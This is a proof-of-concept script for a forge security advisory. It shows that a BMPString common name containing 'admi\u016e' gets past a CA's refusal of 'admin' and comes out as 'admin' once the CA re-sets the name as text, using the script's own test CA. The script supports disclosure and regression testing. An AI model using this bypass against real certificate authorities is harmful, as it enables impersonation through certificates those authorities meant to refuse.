// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-v27q-xm59-5w47
//
// Stephan Lipp (@sphl, Ada Logics), found with Anthropic's Claude
//
// Regression tests: tests/unit/x509.js ("names with characters
// above 0xFF").
//
// Run: node tests/pocs/ghsa-v27q-xm59-5w47.js

// CA that checks a CSR common name and reuses it as text (setSubject({name, value})) signs and issues a different name.
// The CSR carries the CN as a BMPString. Own test CA and keys only. Output is DER via Buffer.from(..,'binary').
const forge = require('../..'); const crypto = require('crypto');
const {pki, asn1} = forge, HASH = 'sha384'; const C = asn1.Class.UNIVERSAL, T = asn1.Type;
const kp = () => { const k = crypto.generateKeyPairSync('rsa', {modulusLength: 3072});
  return {priv: pki.privateKeyFromPem(k.privateKey.export({type:'pkcs1', format:'pem'})), pub: pki.publicKeyFromPem(k.publicKey.export({type:'spki', format:'pem'})), n: k}; };
const ca = kp(), rq = kp(); const S = a => asn1.create(C, T.SEQUENCE, true, a), O = o => asn1.create(C, T.OID, false, asn1.oidToDer(o).getBytes());
function csr(org, cn, type) {
  const rdn = (o, t, v) => asn1.create(C, T.SET, true, [S([O(o), asn1.create(C, t, false, v)])]);
  const cri = S([asn1.create(C, T.INTEGER, false, '\0'), S([rdn('2.5.4.10', T.PRINTABLESTRING, org), rdn('2.5.4.3', type, cn)]), pki.publicKeyToAsn1(rq.pub), asn1.create(asn1.Class.CONTEXT_SPECIFIC, 0, true, [])]);
  const sig = crypto.sign(HASH, Buffer.from(asn1.toDer(cri).getBytes(), 'binary'), rq.n.privateKey).toString('binary');
  return asn1.toDer(S([cri, S([O(pki.oids[HASH + 'WithRSAEncryption']), asn1.create(C, T.NULL, false, '')]), asn1.create(C, T.BITSTRING, false, '\0' + sig)])).getBytes();
}
function issue(der, policy) { try {
  const q = pki.certificationRequestFromAsn1(asn1.fromDer(der), true); if (!q.verify()) return {err: 'csr signature'};
  const c = pki.createCertificate(); c.publicKey = q.publicKey; c.serialNumber = '01';
  c.validity.notBefore = new Date(Date.now()-864e5); c.validity.notAfter = new Date(Date.now()+864e5);
  c.setIssuer([{name:'commonName', value:'Test CA'}]); const err = policy(q, c); if (err) return {err};
  c.sign(ca.priv, forge.md[HASH].create());
  return {der: Buffer.from(asn1.toDer(pki.certificateToAsn1(c)).getBytes(), 'binary')};
} catch (e) { return {err: 'library threw: ' + e.message}; } }
const show = (d, f) => { try { const x = new crypto.X509Certificate(d); return f(x) + ' verify ' + x.verify(ca.n.publicKey); } catch (e) { return 'does not parse'; } };
const cnOf = x => x.subject.split('\n').pop();
const text = (q, c) => { const v = q.subject.getField('CN').value; if (v === 'admin') return 'refused admin';
  c.setSubject([{name:'organizationName', value:q.subject.getField('O').value}, {name:'commonName', value:v}]); };
const pass = (q, c) => { if (q.subject.getField('CN').value === 'admin') return 'refused admin'; c.setSubject(q.subject.attributes); };
console.log(`parameters: CA key RSA-${ca.pub.n.bitLength()}, requester key RSA-${rq.pub.n.bitLength()}, CSRs and certificates signed with ${HASH}WithRSAEncryption`);
let r;
r = issue(csr('o', 'admin', T.BMPSTRING), text); console.log('control N1 asks admin:', r.err || show(r.der, cnOf));
r = issue(csr('o', 'alice', T.BMPSTRING), text); console.log('control N2 asks alice:', r.err || show(r.der, cnOf));
r = issue(csr('o', 'admi\u016e', T.BMPSTRING), pass); console.log('control N3 subject passed through:', r.err || show(r.der, x => JSON.stringify(cnOf(x)).replace(/[^ -~]/g, c => '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0'))));
r = issue(csr('o', 'admi\u016e', T.BMPSTRING), text); console.log('TEST N4 asks admi\\u016e, re-set as text:', r.err || 'as issued: ' + show(r.der, cnOf));
